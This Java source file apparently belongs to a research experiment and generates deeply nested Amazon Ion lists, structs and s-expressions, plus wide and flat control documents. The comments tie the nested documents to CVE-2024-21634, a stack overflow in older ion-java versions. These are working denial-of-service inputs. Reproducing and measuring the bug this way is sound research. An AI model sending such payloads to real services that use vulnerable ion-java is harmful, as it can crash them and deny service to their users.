package io.github.ssc_fort.experiments.ion;

import java.nio.charset.StandardCharsets;

/**
 * Depth-parameterised Amazon Ion (text) generators {@code g(n)} for the ion-java experiment. Each
 * returns an Ion text document as bytes, so <b>no library is needed to generate</b> — the trigger
 * (ion-java's loader materializing the document into the {@code IonValue} model) is where the
 * recursive work runs. All documents are valid Ion.
 *
 * <p>Deeply nested container documents map to <b>CVE-2024-21634</b> (Ion Java StackOverflow, fixed
 * in 1.10.5): loading deeply nested Ion into the {@code IonValue} model recurses and overflows the
 * stack on affected versions.
 */
public final class IonGenerators {

    private IonGenerators() {}

    // ---- 01: deeply nested list [[[ ... 0 ... ]]] -> loader/DOM recursion (CVE-2024-21634) ----
    public static byte[] nestedList(int depth) {
        int n = Math.max(1, depth);
        StringBuilder sb = new StringBuilder(2 * n + 1);
        for (int i = 0; i < n; i++) sb.append('[');
        sb.append('0');
        for (int i = 0; i < n; i++) sb.append(']');
        return sb.toString().getBytes(StandardCharsets.UTF_8);
    }

    // ---- 02: deeply nested struct {a:{a:{ ... a:0 ... }}} -> same recursion, struct topology ----
    public static byte[] nestedStruct(int depth) {
        int n = Math.max(1, depth);
        StringBuilder sb = new StringBuilder();
        for (int i = 0; i < n; i++) sb.append("{a:");
        sb.append('0');
        for (int i = 0; i < n; i++) sb.append('}');
        return sb.toString().getBytes(StandardCharsets.UTF_8);
    }

    // ---- 03: deeply nested s-expression ((( ... 0 ... ))) -> recursion, Ion-specific type ----
    public static byte[] nestedSexp(int depth) {
        int n = Math.max(1, depth);
        StringBuilder sb = new StringBuilder(2 * n + 1);
        for (int i = 0; i < n; i++) sb.append('(');
        sb.append('0');
        for (int i = 0; i < n; i++) sb.append(')');
        return sb.toString().getBytes(StandardCharsets.UTF_8);
    }

    // ---- 04: wide (non-nested) struct {f0:0,f1:0, ... } -> width, not depth (discriminator) ----
    public static byte[] wideStruct(int depth) {
        int n = Math.max(1, depth);
        StringBuilder sb = new StringBuilder(6 * n + 2);
        sb.append('{');
        for (int i = 0; i < n; i++) { if (i > 0) sb.append(','); sb.append('f').append(i).append(":0"); }
        sb.append('}');
        return sb.toString().getBytes(StandardCharsets.UTF_8);
    }

    // ---- control: flat list [0,1,2,...,n-1] (linear) ----
    public static byte[] flat(int n) {
        int m = Math.max(1, n);
        StringBuilder sb = new StringBuilder("[");
        for (int i = 0; i < m; i++) { if (i > 0) sb.append(','); sb.append(i); }
        sb.append(']');
        return sb.toString().getBytes(StandardCharsets.UTF_8);
    }

    public static void main(String[] args) throws Exception {
        String dir = args.length > 0 ? args[0] : ".";
        int n = args.length > 1 ? Integer.parseInt(args[1]) : 6;
        java.nio.file.Files.write(java.nio.file.Paths.get(dir, "nested-list-" + n + ".ion"), nestedList(n));
        java.nio.file.Files.write(java.nio.file.Paths.get(dir, "nested-struct-" + n + ".ion"), nestedStruct(n));
        java.nio.file.Files.write(java.nio.file.Paths.get(dir, "nested-sexp-" + n + ".ion"), nestedSexp(n));
        java.nio.file.Files.write(java.nio.file.Paths.get(dir, "wide-struct-" + n + ".ion"), wideStruct(n));
        System.out.println("wrote 4 samples at depth " + n);
    }
}
